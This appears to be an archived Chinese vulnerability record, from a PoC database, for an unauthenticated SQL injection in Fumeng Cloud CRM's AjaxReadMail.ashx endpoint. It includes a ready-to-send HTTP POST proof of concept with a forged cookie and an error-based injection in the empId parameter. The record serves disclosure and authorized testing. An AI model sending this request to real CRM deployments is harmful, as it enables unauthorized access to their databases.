---
title: 孚盟云CRM /m/Dingding/Ajax/AjaxReadMail.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Fuma
biupoc_url: https://poc.biu.life/ti/fVMma_ctnaCu76PZ2PjaHD8UXyiBCO7UbNArFlI0Qfs8Rd5aFJgUYd8au-DuxaGd4NbtgJKqfC9BC7nGW_nKWKr1AOJoAQkhljfIWnyD5yt_fvSL5g
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxReadMail-sqli.html
- https://www.gm7.org/archives/37540
- https://zone.ci/secarticles/wx/492669.html
- https://www.ddpoc.com/DVB-2026-10723.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
- https://mrxn.net/record/202601
---

# 孚盟云CRM /m/Dingding/Ajax/AjaxReadMail.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fVMma_ctnaCu76PZ2PjaHD8UXyiBCO7UbNArFlI0Qfs8Rd5aFJgUYd8au-DuxaGd4NbtgJKqfC9BC7nGW_nKWKr1AOJoAQkhljfIWnyD5yt_fvSL5g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

孚盟云 CRM 系统中，/m/Dingding/Ajax/AjaxReadMail.ashx 接口的 getHeadImage 方法存在 SQL 注入漏洞，该接口在处理用户传入参数时未进行有效的过滤和参数化处理，攻击者可构造恶意 SQL 语句注入后台数据库查询，从而在未授权的情况下获取数据库中的敏感信息。

## PoC

```http
POST /m/Dingding/Ajax/AjaxReadMail.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 86
Cookie: UserCookie={"empId":"1","corpId": "1"}

method=GetEmpPic&empId='-1/convert(int,char(126)%2bchar(78)%2bchar(106)%2bchar(126))--
```

独立文件：[`pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxreadmail-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxreadmail-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fuma
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxReadMail-sqli.html
- https://www.gm7.org/archives/37540
- https://zone.ci/secarticles/wx/492669.html
- https://www.ddpoc.com/DVB-2026-10723.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
- https://mrxn.net/record/202601
